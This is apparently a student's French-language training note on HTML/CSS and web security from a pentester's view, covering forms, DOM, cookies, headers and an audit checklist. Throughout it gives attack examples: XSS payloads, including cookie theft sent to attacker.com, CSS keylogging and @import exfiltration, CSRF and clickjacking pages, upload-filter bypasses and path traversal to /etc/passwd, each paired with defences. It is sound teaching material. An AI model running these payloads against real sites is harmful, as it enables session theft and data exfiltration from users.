# HTML/CSS / Fondamentaux et Impact Sécurité

> Mes notes sur HTML/CSS avec le double angle : comprendre la techno comme un dev, et exploiter/sécuriser comme un pentester.

---

## Table des matières

1. [Pourquoi je dois maîtriser HTML/CSS en cybersécurité](#1-pourquoi-je-dois-maîtriser-htmlcss-en-cybersécurité)
2. [HTML / Structure d'une page](#2-html--structure-dune-page)
3. [Les balises HTML essentielles](#3-les-balises-html-essentielles)
4. [Les formulaires HTML / La surface d'attaque principale](#4-les-formulaires-html--la-surface-dattaque-principale)
5. [Attributs HTML et leur impact sécurité](#5-attributs-html-et-leur-impact-sécurité)
6. [CSS / Styling et risques associés](#6-css--styling-et-risques-associés)
7. [Le DOM / Document Object Model](#7-le-dom--document-object-model)
8. [Les iframes / Vecteur d'attaque privilégié](#8-les-iframes--vecteur-dattaque-privilégié)
9. [Cookies et stockage navigateur](#9-cookies-et-stockage-navigateur)
10. [Headers HTTP de sécurité](#10-headers-http-de-sécurité)
11. [Vulnérabilités spécifiques HTML/CSS](#11-vulnérabilités-spécifiques-htmlcss)
12. [Lire une page HTML comme un pentester](#12-lire-une-page-html-comme-un-pentester)
13. [Mémo rapide](#13-mémo-rapide)

---

## 1. Pourquoi je dois maîtriser HTML/CSS en cybersécurité

HTML et CSS sont les langages du front-end web. Tout ce qui s'affiche dans un navigateur est rendu via HTML (la structure) et CSS (le style).

En pentest web, je passe 80% de mon temps à lire du HTML et à comprendre ce que fait l'application côté client. Sans cette base, je suis aveugle.

**Ce que je gagne en maîtrisant HTML/CSS** :
- Identifier rapidement les surfaces d'attaque (formulaires, paramètres, endpoints)
- Construire des payloads XSS efficaces
- Comprendre comment fonctionne le clickjacking
- Détecter les cookies sensibles exposés
- Lire les CSP (Content Security Policy) et identifier leurs failles
- Construire des PoC de CSRF crédibles

**Règle d'or à retenir** : Le front-end appartient entièrement à l'utilisateur. Toute "sécurité" implémentée côté client peut être contournée. Les vraies protections sont côté serveur.

---

## 2. HTML / Structure d'une page

### Anatomie d'une page HTML

```html
<!DOCTYPE html>                              <!-- Déclaration du type de document -->
<html lang="fr">                              <!-- Racine, langue déclarée -->
<head>                                        <!-- Métadonnées invisibles -->
    <meta charset="UTF-8">                    <!-- Encodage des caractères -->
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Ma page</title>                    <!-- Titre dans l'onglet -->
    <link rel="stylesheet" href="style.css">  <!-- Import CSS -->
    <script src="app.js"></script>            <!-- Import JS -->
</head>
<body>                                        <!-- Contenu visible -->
    <header>...</header>
    <main>
        <h1>Titre principal</h1>
        <p>Un paragraphe.</p>
    </main>
    <footer>...</footer>
</body>
</html>
```

### Ce qu'un pentester regarde en priorité

```html
<!-- Indices intéressants à chercher dans le head -->
<meta name="generator" content="WordPress 5.8.2">    <!-- Version exposée → CVE potentielles -->
<meta name="author" content="John Doe">              <!-- Username valide pour brute force -->
<link rel="stylesheet" href="/css/admin.css">        <!-- Fichier admin existe -->
<script src="/api/v2/config.js"></script>            <!-- Endpoint API à explorer -->
<!-- Internal use only -->                            <!-- Commentaire qui en dit trop -->
```

**Pourquoi c'est important** :
- Les commentaires HTML (`<!-- -->`) sont visibles par tous, et les développeurs y laissent souvent des notes sensibles (TODO, mots de passe de test, endpoints internes)
- Les balises `<meta>` exposent les versions de CMS, permettant de chercher des CVE
- Les imports de fichiers révèlent la structure du site

### Le concept de DOM (Document Object Model)

Le DOM est la représentation en arbre du HTML par le navigateur. Quand JavaScript modifie une page, il manipule le DOM.

```
html
├── head
│   ├── title
│   └── meta
└── body
    ├── header
    ├── main
    │   ├── h1
    │   └── p
    └── footer
```

**En sécurité** : Les attaques DOM-based XSS exploitent les manipulations JavaScript du DOM. Comprendre cette structure est obligatoire pour analyser ces vulnérabilités.

---

## 3. Les balises HTML essentielles

### Balises de structure

```html
<div>          <!-- Conteneur générique (block) -->
<span>         <!-- Conteneur générique (inline) -->
<header>       <!-- En-tête de page/section -->
<footer>       <!-- Pied de page -->
<main>         <!-- Contenu principal -->
<article>      <!-- Article autonome -->
<section>      <!-- Section thématique -->
<nav>          <!-- Navigation -->
<aside>        <!-- Contenu annexe -->
```

**Impact sécurité** : Ces balises sont neutres. Pas de vecteur d'attaque direct, mais leur compréhension est nécessaire pour injecter du contenu malveillant au bon endroit.

### Balises de texte

```html
<h1> à <h6>    <!-- Titres hiérarchiques -->
<p>            <!-- Paragraphe -->
<a href="">    <!-- Lien hypertexte -->
<strong>       <!-- Texte important -->
<em>           <!-- Texte mis en évidence -->
<br>           <!-- Saut de ligne -->
<hr>           <!-- Séparateur horizontal -->
```

**Impact sécurité / Les liens `<a>`** :

```html
<!-- Lien classique -->
<a href="https://example.com">Lien</a>

<!-- Lien dangereux / target="_blank" sans rel -->
<a href="https://attacker.com" target="_blank">Cliquez ici</a>
```

**Vulnérabilité Tabnabbing** : Quand on utilise `target="_blank"` sans `rel="noopener noreferrer"`, la page ouverte peut manipuler la page d'origine via `window.opener`.

**Exploitation** :
```javascript
// Code injecté sur attacker.com
window.opener.location = "https://fake-login.com";
// → la page d'origine est redirigée vers un faux site de phishing
```

**Protection** :
```html
<a href="https://example.com" target="_blank" rel="noopener noreferrer">Sécurisé</a>
```

### Balises media

```html
<img src="image.jpg" alt="Description">
<video src="video.mp4" controls></video>
<audio src="sound.mp3" controls></audio>
<iframe src="https://other-site.com"></iframe>
```

**Impact sécurité / `<img>`** :

```html
<!-- Vecteur XSS classique -->
<img src=x onerror="alert(1)">
<!-- Si l'image ne charge pas, l'onerror exécute du JS -->

<!-- Vecteur SSRF via images dynamiques -->
<img src="https://target.com/proxy?url=http://127.0.0.1:8080/admin">
```

**Pourquoi `<img>` est utile en XSS** :
- Pas de balise `<script>` requise (contourne les filtres simples)
- L'attribut `onerror` exécute du JavaScript
- Toujours autorisé en HTML (filtré difficilement)

### Balises de script et style

```html
<script>
    // JavaScript inline
    alert('Hello');
</script>

<script src="external.js"></script>  <!-- JavaScript externe -->

<style>
    /* CSS inline */
    body { color: red; }
</style>

<link rel="stylesheet" href="style.css">  <!-- CSS externe -->
```

**Impact sécurité / `<script>`** :
La balise la plus puissante du HTML. Toute la sécurité front-end tourne autour de la question : "qui peut injecter un `<script>` ?"

```html
<!-- XSS basique -->
<script>alert(1)</script>

<!-- XSS de vol de cookie -->
<script>
    fetch('http://attacker.com/?c=' + document.cookie);
</script>

<!-- XSS qui appelle un script externe (charge plus de payload) -->
<script src="http://attacker.com/payload.js"></script>
```

---

## 4. Les formulaires HTML / La surface d'attaque principale

Les formulaires sont les points d'entrée principaux pour la plupart des attaques web (SQLi, XSS, CSRF, File Upload, etc.).

### Structure d'un formulaire

```html
<form action="/login" method="POST" enctype="application/x-www-form-urlencoded">
    <input type="text" name="username" placeholder="Username" required>
    <input type="password" name="password" placeholder="Password" required>
    <button type="submit">Se connecter</button>
</form>
```

**Décomposition** :
- `action` / URL qui reçoit les données
- `method` / GET (URL) ou POST (body)
- `enctype` / Format d'encodage des données
- `name` / Nom du paramètre côté serveur

### Types d'inputs et leurs particularités

```html
<input type="text">          <!-- Texte libre -->
<input type="password">      <!-- Caché à l'écran (mais visible dans le DOM !) -->
<input type="email">         <!-- Validation format email côté client -->
<input type="number">        <!-- Chiffres uniquement (côté client) -->
<input type="tel">           <!-- Téléphone (pas de validation par défaut) -->
<input type="url">           <!-- URL (validation format) -->
<input type="date">          <!-- Date picker -->
<input type="file">          <!-- Upload de fichier -->
<input type="hidden">        <!-- Champ invisible (mais lisible dans le source !) -->
<input type="checkbox">      <!-- Case à cocher -->
<input type="radio">         <!-- Bouton radio -->
<select>...<option>          <!-- Liste déroulante -->
<textarea>                   <!-- Texte multi-ligne -->
```

### Impact sécurité des différents types

#### `type="hidden"` / Le piège du débutant

```html
<form>
    <input type="hidden" name="user_role" value="user">
    <input type="hidden" name="price" value="29.99">
    <input type="hidden" name="user_id" value="1042">
</form>
```

**Erreur de conception** : Le développeur pense que "hidden" signifie "sécurisé". En réalité, c'est juste invisible à l'écran. Le pentester voit ces champs en :
- Inspectant le HTML (F12 ou Ctrl+U)
- Interceptant la requête avec Burp Suite

**Exploitation** :
```http
POST /checkout HTTP/1.1

# Original
user_id=1042&price=29.99&user_role=user

# Modifié avec Burp
user_id=1042&price=0.01&user_role=admin
```

**Règle** : Ne jamais faire confiance à un champ `hidden`. Tout doit être validé côté serveur.

#### `type="email"` et autres validations côté client

```html
<input type="email" required pattern="[a-z]+@[a-z]+\.[a-z]+">
```

**Limite** : Validation purement front-end. Avec Burp Suite, le pentester soumet une valeur valide pour passer le filtre, puis modifie la requête interceptée. La validation est totalement contournée.

#### `type="file"` / Le vecteur d'upload

```html
<form action="/upload" method="POST" enctype="multipart/form-data">
    <input type="file" name="avatar" accept=".jpg,.png">
    <button>Upload</button>
</form>
```

**Vulnérabilités potentielles** :
- Upload de fichiers exécutables (.php, .jsp, .aspx) → RCE
- Upload de fichiers malveillants (XSS dans SVG, malware)
- Path traversal (`../../../etc/passwd` dans le nom du fichier)
- Contournement de filtres MIME

**Exemple de bypass** :

```bash
# Le serveur filtre les .php → on tente :
shell.php           # Bloqué
shell.PHP           # Parfois bypass (case sensitivity)
shell.php.jpg       # Si double extension acceptée
shell.php%00.jpg    # Null byte injection (vieilles versions PHP)
shell.phtml         # Extension PHP alternative
shell.phar          # Idem
```

### Méthodes GET vs POST

```html
<form method="GET">  <!-- Données dans l'URL : ?param=value -->
<form method="POST"> <!-- Données dans le body -->
```

**Impact sécurité** :
- `GET` / Visible dans les logs serveur, l'historique navigateur, le referer header → JAMAIS pour des données sensibles
- `POST` / Données dans le body, moins exposées (mais toujours interceptables par Burp)

### CSRF Tokens

```html
<form action="/transfer" method="POST">
    <input type="hidden" name="csrf_token" value="aBc123XyZ">
    <input type="text" name="amount">
    <button>Transférer</button>
</form>
```

**Principe** : Le serveur génère un token unique par session. Sans ce token, les requêtes sont rejetées. Empêche les attaques CSRF (Cross-Site Request Forgery).

**Comment je teste en pentest** :
- Le token est-il réellement vérifié serveur (essayer de le supprimer ou modifier) ?
- Le token est-il aléatoire ou prévisible ?
- Le token expire-t-il avec la session ?

---

## 5. Attributs HTML et leur impact sécurité

### Attributs de sécurité importants

#### `autocomplete`

```html
<input type="password" autocomplete="off">
<input type="text" name="cc-number" autocomplete="off">
```

**Pourquoi** : Empêche le navigateur de sauvegarder/auto-remplir les données sensibles. Utilisé pour les mots de passe, numéros de carte bancaire.

#### `target="_blank"` et `rel`

```html
<!-- DANGEREUX -->
<a href="https://example.com" target="_blank">Lien</a>

<!-- SÉCURISÉ -->
<a href="https://example.com" target="_blank" rel="noopener noreferrer">Lien</a>
```

**Détail des valeurs `rel`** :
- `noopener` / Empêche `window.opener` de la nouvelle page → bloque tabnabbing
- `noreferrer` / N'envoie pas le header Referer → protège la vie privée
- `nofollow` / Indique aux moteurs de recherche de ne pas suivre (SEO)

#### `crossorigin` et `integrity` (Subresource Integrity)

```html
<!-- Sans protection -->
<script src="https://cdn.example.com/jquery.js"></script>

<!-- Avec SRI -->
<script 
    src="https://cdn.example.com/jquery.js"
    integrity="sha384-abc123..."
    crossorigin="anonymous">
</script>
```

**Pourquoi SRI** : Si le CDN est compromis et que jquery.js est modifié, le hash ne correspondra plus et le navigateur refusera de charger le script.

#### Attributs ARIA (accessibilité, mais aussi sécurité)

```html
<input type="password" aria-label="Mot de passe">
<button aria-hidden="true">Cacher</button>
```

**Impact** : Peu d'impact direct sur la sécurité, mais ces attributs peuvent révéler la structure logique de l'application.

### Attributs d'événements / Le terrain de jeu XSS

```html
<!-- Tous ces attributs déclenchent du JavaScript -->
<div onclick="...">
<button onmouseover="...">
<input onfocus="...">
<img onerror="...">
<body onload="...">
<svg onload="...">
<iframe onload="...">
<form onsubmit="...">
<input onchange="...">
<select onchange="...">
```

**En XSS** : Ces attributs sont les vecteurs principaux quand `<script>` est filtré.

**Exemples de payloads** :

```html
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<input autofocus onfocus=alert(1)>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
```

---

## 6. CSS / Styling et risques associés

### Bases du CSS

```css
/* Sélecteur de balise */
p { color: red; }

/* Sélecteur de classe */
.warning { background: yellow; }

/* Sélecteur d'ID */
#header { font-size: 24px; }

/* Sélecteur combiné */
div.container > p { margin: 10px; }

/* Pseudo-classes */
a:hover { color: blue; }
input:focus { border: 2px solid red; }
```

### Méthodes d'inclusion CSS

```html
<!-- Inline (style direct sur l'élément) -->
<p style="color: red;">Texte</p>

<!-- Internal (dans une balise style) -->
<style>
    p { color: red; }
</style>

<!-- External (fichier séparé) -->
<link rel="stylesheet" href="style.css">
```

### CSS Injection / Vulnérabilité méconnue

Le CSS peut être utilisé pour exfiltrer des données dans certains contextes.

#### Exemple / CSS Keylogging

Si l'attaquant peut injecter du CSS, il peut "logger" certains caractères tapés grâce aux sélecteurs `input[value^="x"]` :

```css
input[value^="a"] { background: url(http://attacker.com/log?char=a); }
input[value^="b"] { background: url(http://attacker.com/log?char=b); }
input[value^="c"] { background: url(http://attacker.com/log?char=c); }
/* ... pour chaque lettre */
```

**Comment ça marche** :
- Quand l'utilisateur tape "a", le sélecteur `[value^="a"]` matche
- Le navigateur charge l'image depuis attacker.com
- L'attaquant voit dans ses logs : `?char=a`

**Limites** : Fonctionne mieux sur les attributs `value` mis à jour côté client. Sur certains champs (password notamment), les valeurs ne sont pas dans l'attribut.

### CSS et clickjacking

Le clickjacking utilise CSS pour superposer des iframes invisibles sur des boutons légitimes :

```html
<style>
    iframe {
        opacity: 0.0001;       /* Quasi invisible mais cliquable */
        position: absolute;
        top: 0; left: 0;
        width: 100%; height: 100%;
        z-index: 999;
    }
    .fake-button {
        position: absolute;
        top: 100px; left: 100px;
        z-index: 1;
    }
</style>

<button class="fake-button">Cliquez ici pour gagner !</button>
<iframe src="https://bank.com/transfer?amount=1000"></iframe>
```

**Résultat** : L'utilisateur croit cliquer sur "Gagner", mais clique en réalité sur le bouton de transfert bancaire dans l'iframe invisible.

**Protection** : Headers `X-Frame-Options: DENY` ou `Content-Security-Policy: frame-ancestors 'none'` (voir section 10).

### CSS Exfiltration via `@import`

```css
@import url(http://attacker.com/log?data=stolen);
```

Si le CSS est dynamiquement généré avec des données sensibles, l'attaquant peut les exfiltrer.

---

## 7. Le DOM / Document Object Model

### Qu'est-ce que le DOM ?

Le DOM est la représentation programmable du HTML. JavaScript manipule le DOM pour rendre les pages interactives.

```javascript
// Lire un élément
document.getElementById('username').value

// Modifier un élément
document.querySelector('h1').textContent = 'Nouveau titre'

// Créer un nouvel élément
const newDiv = document.createElement('div');
document.body.appendChild(newDiv);

// Supprimer un élément
document.getElementById('ad').remove();
```

### DOM-based XSS

Le DOM-based XSS est une variante de XSS où la vulnérabilité est entièrement côté client. Le serveur n'est jamais impliqué dans la réflexion.

**Exemple vulnérable** :

```html
<!-- URL : https://example.com/page#name=Pierre -->
<script>
    // Récupère le fragment d'URL après #
    const name = location.hash.substring(6);  // "Pierre"
    
    // Injection directe dans le DOM
    document.getElementById('greeting').innerHTML = 'Bonjour ' + name;
</script>
```

**Exploitation** :
```
URL malveillante : https://example.com/page#name=<img src=x onerror=alert(1)>
```

Le serveur ne voit jamais ce fragment (les fragments d'URL `#...` ne sont pas envoyés au serveur). La vulnérabilité est 100% côté navigateur.

**Sources DOM dangereuses** :
- `location.hash`
- `location.search`
- `document.cookie`
- `document.referrer`
- `window.name`
- `localStorage` / `sessionStorage`

**Sinks DOM dangereux** :
- `innerHTML`
- `outerHTML`
- `document.write`
- `eval()`
- `setTimeout(string)`
- `Function()`

---

## 8. Les iframes / Vecteur d'attaque privilégié

### Fonctionnement basique

```html
<iframe src="https://other-site.com" width="500" height="300"></iframe>
```

Une iframe embarque une page d'un autre site dans la page actuelle. Utilisé pour : publicités, widgets, vidéos YouTube embarquées, paiements Stripe.

### Vulnérabilité Clickjacking

Détaillé section 6. L'iframe invisible superposée sur des éléments légitimes pour piéger l'utilisateur.

### Same-Origin Policy (SOP)

Le navigateur impose une "Same-Origin Policy" : une page sur `example.com` ne peut pas lire le contenu d'une iframe sur `other-site.com`. Sans cette protection, n'importe quel site pourrait lire ton compte bancaire embarqué en iframe.

```javascript
// Sur example.com
const iframe = document.querySelector('iframe');
iframe.contentWindow.document.body  // ERREUR si iframe pointe vers un autre domaine
```

**Origine** = scheme + host + port (`https://example.com:443`)

### postMessage / Communication inter-origines

Pour communiquer entre origines différentes, l'API `postMessage` :

```javascript
// Page parent
const iframe = document.querySelector('iframe');
iframe.contentWindow.postMessage('Hello', 'https://other-site.com');

// Page enfant (dans l'iframe)
window.addEventListener('message', (e) => {
    if (e.origin !== 'https://example.com') return;  // Vérification critique
    console.log('Message reçu :', e.data);
});
```

**Vulnérabilité fréquente** : Ne pas vérifier `e.origin`. Si le développeur oublie cette vérification, n'importe quel site peut envoyer des messages malveillants.

### Sandbox

```html
<iframe src="https://untrusted.com" sandbox></iframe>
<iframe src="https://untrusted.com" sandbox="allow-scripts allow-same-origin"></iframe>
```

**L'attribut sandbox restreint les capacités de l'iframe** :
- Pas de JavaScript par défaut
- Pas d'accès aux cookies de la page parent
- Pas de soumission de formulaires
- Pas d'ouverture de popups

Permissions à autoriser explicitement :
- `allow-scripts` / Permet JavaScript
- `allow-same-origin` / Conserve l'origine
- `allow-forms` / Permet les formulaires
- `allow-popups` / Permet `window.open`

---

## 9. Cookies et stockage navigateur

### Cookies / Le pilier des sessions web

```html
<!-- Set-Cookie envoyé par le serveur dans le header HTTP -->
Set-Cookie: session=abc123; Path=/; HttpOnly; Secure; SameSite=Strict
```

**Attributs critiques** :

| Attribut | Rôle | Impact sécurité |
|---|---|---|
| `HttpOnly` | Inaccessible via JavaScript | Empêche le vol via XSS |
| `Secure` | Transmis uniquement en HTTPS | Empêche l'interception en clair |
| `SameSite=Strict` | Pas envoyé sur les requêtes cross-site | Protège du CSRF |
| `SameSite=Lax` | Envoyé sur navigation top-level | Compromis CSRF/UX |
| `Path` | Limite l'envoi à un chemin | Cloisonnement |
| `Domain` | Limite à un domaine | Cloisonnement |
| `Expires` | Date d'expiration | Persistance |
| `Max-Age` | Durée de vie en secondes | Persistance |

### Lecture des cookies en JavaScript

```javascript
// Lecture de TOUS les cookies (sauf HttpOnly)
document.cookie
// → "session=abc123; theme=dark; lang=fr"

// Cookie HttpOnly ?
// document.cookie ne le verra pas
// → C'est ce qu'on veut pour le cookie de session
```

### localStorage / sessionStorage

```javascript
// localStorage (persiste même après fermeture du navigateur)
localStorage.setItem('token', 'eyJhbGc...');
const token = localStorage.getItem('token');
localStorage.removeItem('token');

// sessionStorage (effacé à la fermeture de l'onglet)
sessionStorage.setItem('temp_data', 'value');
```

**Mauvaise pratique fréquente** : Stocker des JWT dans `localStorage`.

**Pourquoi c'est mauvais** :
- `localStorage` est accessible via JavaScript
- En cas de XSS, l'attaquant peut voler le JWT
- Pas de protection équivalente à `HttpOnly` pour les cookies

**Bonne pratique** : Stocker les tokens d'authentification dans des cookies `HttpOnly` + `Secure` + `SameSite=Strict`.

---

## 10. Headers HTTP de sécurité

Les headers HTTP de sécurité sont la première ligne de défense côté serveur. Leur présence (ou absence) détermine la résistance d'une application aux attaques classiques.

### Content-Security-Policy (CSP)

Le header le plus puissant. Contrôle quelles sources de contenu sont autorisées.

```http
Content-Security-Policy: default-src 'self'; script-src 'self' https://cdn.trusted.com; style-src 'self' 'unsafe-inline'; img-src *
```

**Décomposition** :
- `default-src 'self'` / Par défaut, tout doit venir du même domaine
- `script-src 'self' https://cdn.trusted.com` / Scripts depuis le domaine + CDN spécifique
- `style-src 'self' 'unsafe-inline'` / CSS du domaine + styles inline autorisés
- `img-src *` / Images depuis n'importe où

**En XSS** : Une bonne CSP empêche l'exécution de scripts injectés, même si le HTML est altéré. La CSP est ma première vérification quand je cherche du XSS.

**Pour identifier les CSP faibles** :

```bash
# Récupérer le header CSP
curl -I https://target.com | grep -i "content-security"
```

**Bypass CSP courants** :
- `'unsafe-inline'` dans `script-src` → permet `<script>` inline
- `'unsafe-eval'` → permet `eval()`
- CDN trop permissif (jsdelivr, googleapis) → upload de JS sur ces CDN
- JSONP endpoints (callback paramètre)

### X-Frame-Options

```http
X-Frame-Options: DENY                    # Aucun framing possible
X-Frame-Options: SAMEORIGIN              # Framing autorisé même origine seulement
X-Frame-Options: ALLOW-FROM https://...  # Domaine spécifique (déprécié)
```

**Protection** : Anti-clickjacking. Empêche d'autres sites d'embarquer la page en iframe.

### Strict-Transport-Security (HSTS)

```http
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload
```

**Protection** : Force le navigateur à utiliser HTTPS pendant 1 an (31536000 secondes). Empêche les attaques SSL stripping.

### X-Content-Type-Options

```http
X-Content-Type-Options: nosniff
```

**Protection** : Force le navigateur à respecter le Content-Type déclaré. Sans ce header, le navigateur peut deviner (sniff) le type et exécuter un fichier malveillant comme script.

### Referrer-Policy

```http
Referrer-Policy: no-referrer
Referrer-Policy: strict-origin-when-cross-origin
```

**Protection** : Contrôle quelles informations sont envoyées dans le header `Referer`. Évite les fuites d'URL sensibles.

### Permissions-Policy (anciennement Feature-Policy)

```http
Permissions-Policy: geolocation=(), microphone=(), camera=()
```

**Protection** : Désactive l'accès à des APIs sensibles du navigateur.

---

## 11. Vulnérabilités spécifiques HTML/CSS

### XSS / Cross-Site Scripting

Détaillé dans le wiki dédié. Trois types :
- **Reflected** : payload dans l'URL/paramètre, réfléchie dans la réponse
- **Stored** : payload stockée en base, exécutée à chaque consultation
- **DOM-based** : vulnérabilité côté client, jamais reflétée par le serveur

### CSRF / Cross-Site Request Forgery

```html
<!-- Page piège hébergée par l'attaquant -->
<html>
<body>
    <form action="https://bank.com/transfer" method="POST" id="evil">
        <input type="hidden" name="amount" value="1000">
        <input type="hidden" name="to" value="attacker_account">
    </form>
    <script>document.getElementById('evil').submit();</script>
</body>
</html>
```

**Principe** : Forcer le navigateur d'une victime authentifiée à effectuer une action sans son consentement.

**Protections** :
- CSRF tokens uniques par session
- Vérification du header `Origin` ou `Referer`
- Cookies `SameSite=Strict` ou `Lax`

### Clickjacking

Détaillé section 6 et 8.

### Open Redirect

```html
<!-- Lien dynamique -->
<a href="/redirect?url=https://attacker.com">Continuer</a>
```

**Vulnérabilité** : L'application redirige vers une URL fournie par l'utilisateur sans validation. Permet de construire des liens de phishing convaincants :

```
https://legitimate-site.com/redirect?url=https://fake-login-page.com
```

L'utilisateur voit le domaine légitime au début, fait confiance, et arrive sur un site de phishing.

### HTML Injection / Content Injection

Plus subtil que XSS. Injection de HTML sans exécution de script.

```html
<!-- Affichage de "Bonjour Pierre" -->
<p>Bonjour <strong>Pierre</strong></p>

<!-- Avec injection HTML -->
<p>Bonjour <h1>Important</h1></p>
```

**Impact** : Modifier le rendu de la page, créer du contenu trompeur, dégrader l'UX.

### File Inclusion via attributs

Certains attributs `src`, `href`, `action` peuvent référencer des fichiers locaux.

```html
<!-- Vulnérabilité LFI via src dynamique -->
<img src="/load_image.php?file=avatar.jpg">

<!-- Exploitation -->
<img src="/load_image.php?file=../../../etc/passwd">
```

---

## 12. Lire une page HTML comme un pentester

Voici mon processus quand j'arrive sur une page web.

### Étape 1 / Voir le source brut

```
Raccourci : Ctrl+U (Firefox/Chrome) ou clic droit → "Voir le code source"
```

**Ce que je cherche en priorité** :

```html
<!-- 1. Commentaires révélateurs -->
<!-- TODO: ajouter validation côté serveur -->
<!-- Admin login: /admin-panel-v2 -->
<!-- API endpoint: https://api.target.com -->

<!-- 2. Versions de technologie -->
<meta name="generator" content="WordPress 5.8.2">
<script src="/vendor/jquery-1.7.2.min.js"></script>  <!-- Version ancienne ? -->

<!-- 3. Fichiers d'admin/dev -->
<link rel="stylesheet" href="/css/admin.css">
<script src="/js/dev-tools.js"></script>

<!-- 4. Champs hidden avec données sensibles -->
<input type="hidden" name="user_role" value="user">
<input type="hidden" name="csrf_token" value="abc123">

<!-- 5. Endpoints d'API -->
<script>
    fetch('/api/v2/users/profile');
    const API_URL = 'https://api.internal.target.com';
</script>
```

### Étape 2 / Inspecter avec les DevTools

```
Raccourci : F12
```

**Onglets utiles** :

- **Elements** / DOM en live, modifiable
- **Console** / Tester du JS, voir les erreurs
- **Network** / Toutes les requêtes HTTP
- **Application** / Cookies, localStorage, sessionStorage
- **Sources** / Tous les fichiers JS chargés

### Étape 3 / Identifier la surface d'attaque

```
Checklist mentale :

□ Formulaires
  → Quels paramètres ? (name="...")
  → Méthode GET ou POST ?
  → Validation côté client uniquement ?
  → CSRF token présent ?
  → Champs hidden modifiables ?

□ URL et paramètres
  → ?id=, ?file=, ?url= → cibles potentielles
  → Path parameters /user/1042/ → IDOR potentiel

□ Cookies
  → HttpOnly ? Secure ? SameSite ?
  → Format prévisible ?
  → Cookie de role/admin modifiable ?

□ Headers
  → CSP présente ? Faiblesses ?
  → X-Frame-Options défini ?
  → HSTS activé ?

□ JavaScript
  → Sources/sinks dangereux (innerHTML, eval, location.hash) ?
  → Tokens dans localStorage ?
  → Endpoints d'API exposés ?

□ Iframes
  → Origins autorisées ?
  → postMessage sans vérification ?

□ Liens externes
  → target="_blank" sans rel="noopener" ?
  → Open redirects (?url=, ?next=, ?redirect=) ?
```

### Étape 4 / Tester les hypothèses

Pour chaque point identifié, j'envoie la requête dans Burp Repeater et je teste systématiquement :

```
Champ texte         → '  "  <script>alert(1)</script>  {{7*7}}
Paramètre numérique → 1' OR 1=1--   ../../../etc/passwd
Paramètre URL       → http://127.0.0.1  http://attacker.com
Champ hidden        → modifier la valeur (user_id, role, price)
JWT                 → décoder, modifier role, alg:none
```

---

## 13. Mémo rapide

```
Balises à connaître :
<form>          → surface d'attaque principale
<input>         → champ utilisateur
<script>        → exécution JS
<iframe>        → embedding, clickjacking
<a>             → liens, tabnabbing
<img>           → XSS via onerror, SSRF via src

Attributs sensibles :
type="hidden"   → modifiable, ne JAMAIS lui faire confiance
target="_blank" → ajouter rel="noopener noreferrer"
onerror onload  → vecteurs XSS sans <script>
src href action → potentiel LFI/SSRF/Open Redirect

Stockage navigateur :
Cookie HttpOnly   → inaccessible via JS, protégé en XSS
Cookie Secure     → HTTPS uniquement
Cookie SameSite   → protection CSRF
localStorage      → accessible par JS → risque en XSS
sessionStorage    → idem, mais session uniquement

Headers de sécurité à vérifier :
CSP                       → la défense principale anti-XSS
X-Frame-Options           → anti-clickjacking
HSTS                      → anti-SSL stripping
X-Content-Type-Options    → anti-MIME sniffing

Réflexes XSS quand <script> bloqué :
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<input autofocus onfocus=alert(1)>
<details open ontoggle=alert(1)>

Réflexes en arrivant sur une page :
1. Ctrl+U → lire le source
2. F12 → DevTools (Elements, Network, Application)
3. Identifier formulaires, paramètres, cookies, headers
4. Tester avec Burp Repeater
5. Documenter tout dans mes notes

Sources DOM dangereuses :
location.hash, location.search, document.referrer
window.name, document.cookie, localStorage

Sinks DOM dangereux :
innerHTML, outerHTML, document.write
eval(), setTimeout(string), Function()
```

---

## Références

- **MDN Web Docs** : https://developer.mozilla.org/
- **OWASP HTML5 Security Cheat Sheet** : https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html
- **OWASP DOM-based XSS Prevention** : https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html
- **PortSwigger Web Security Academy** : https://portswigger.net/web-security
- **MDN CSS Reference** : https://developer.mozilla.org/en-US/docs/Web/CSS
- **CSP Evaluator (Google)** : https://csp-evaluator.withgoogle.com/
- **Securityheaders.com** : https://securityheaders.com/

---

*Notes de formation / Jedha Cybersécurité / Fullstack RNCP Niveau 6.*
